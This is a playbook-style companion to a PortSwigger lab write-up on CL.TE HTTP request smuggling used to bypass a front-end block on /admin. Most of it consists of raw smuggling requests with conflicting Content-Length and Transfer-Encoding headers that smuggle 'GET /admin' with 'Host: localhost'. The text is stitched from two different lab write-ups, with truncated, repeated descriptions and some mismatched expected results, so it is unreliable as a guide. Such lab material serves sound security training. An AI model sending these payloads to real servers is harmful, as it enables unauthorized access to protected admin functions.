# Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5233E865A7614394`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-6/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-6/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: According to the lab's background, the admin panel is at /admin: Burp Suite HTTP history: However, when we reach there, the application blocks us from accessing to it. How can we bypass that? Now, we can send that request to Burp Suite's Repeater, and test HTTP request smuggling: First, we need to change the request method to POST: Then, we can test is it vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfe

Documented artifact:
POST / HTTP/1.1
Host: 0a2f009403af3669c1fc45c300e100cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 34
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-Foo: x

### exploitation: Exploitation (command 2)

Home page: According to the lab's background, the admin panel is at /admin: Burp Suite HTTP history: However, when we reach there, the application blocks us from accessing to it. How can we bypass that? Now, we can send that request to Burp Suite's Repeater, and test HTTP request smuggling: First, we need to change the request method to POST: Then, we can test is it vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfe

Documented artifact:
POST / HTTP/1.1
Host: 0a2f009403af3669c1fc45c300e100cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 34
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
X-Foo: x

### exploitation: Exploitation (command 3)

Home page: According to the lab's background, the admin panel is at /admin: Burp Suite HTTP history: However, when we reach there, the application blocks us from accessing to it. How can we bypass that? Now, we can send that request to Burp Suite's Repeater, and test HTTP request smuggling: First, we need to change the request method to POST: Then, we can test is it vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfe

Documented artifact:
POST / HTTP/1.1
Host: 0a2f009403af3669c1fc45c300e100cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 34
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Length: 15

bypasspls=

### exploitation: Exploitation

Home page: According to the lab's background, there is an admin panel at /admin. Let's try to access it: Burp Suite HTTP history: As you can see, that path is blocked. To bypass that, we can try to smuggle an evil request. But before we do that, let's test is it vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header) HTTP request smuggling. To do so, we can send a /

Documented artifact:
POST / HTTP/1.1
Host: 0acf00f60450a586c32e10f900470091.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404pls HTTP/1.1
X-Foo: x

**Expected:** returns HTTP status code "500 Internal Server Error".

### exploitation: Exploitation (command 2)

Home page: According to the lab's background, there is an admin panel at /admin. Let's try to access it: Burp Suite HTTP history: As you can see, that path is blocked. To bypass that, we can try to smuggle an evil request. But before we do that, let's test is it vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header) HTTP request smuggling. To do so, we can send a /

Documented artifact:
POST / HTTP/1.1
Host: 0acf00f60450a586c32e10f900470091.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

aa
GET /404pls HTTP/1.1
Host: 0acf00f60450a586c32e10f900470091.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

**Expected:** returns HTTP status code "500 Internal Server Error".

### exploitation: Exploitation (command 3)

Home page: According to the lab's background, there is an admin panel at /admin. Let's try to access it: Burp Suite HTTP history: As you can see, that path is blocked. To bypass that, we can try to smuggle an evil request. But before we do that, let's test is it vulnerable to CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header) or TE.CL (Front-end uses Transfer-Encoding header, back-end uses Content-Length header) HTTP request smuggling. To do so, we can send a /

Documented artifact:
POST / HTTP/1.1
Host: 0acf00f60450a586c32e10f900470091.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

a9
GET /admin HTTP/1.1
Host: 0acf00f60450a586c32e10f900470091.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

**Expected:** returns HTTP status code "500 Internal Server Error".

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-6/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-6/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-7/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
